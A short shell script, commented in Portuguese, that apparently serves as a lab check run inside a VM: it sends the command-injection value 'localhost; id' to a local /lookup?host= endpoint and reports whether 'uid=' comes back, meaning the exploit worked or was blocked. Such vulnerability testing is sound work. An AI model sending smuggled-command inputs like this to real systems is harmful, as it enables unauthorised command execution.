#!/bin/sh
# Dentro da VM. O ataque, sozinho.
# Se aparecer "uid=...", o exploit funcionou. Se não, foi bloqueado.
python3 - <<'EOF'
import urllib.parse, urllib.request
q = urllib.parse.quote("localhost; id", safe="")
print(urllib.request.urlopen("http://127.0.0.1:8080/lookup?host=" + q).read().decode())
EOF
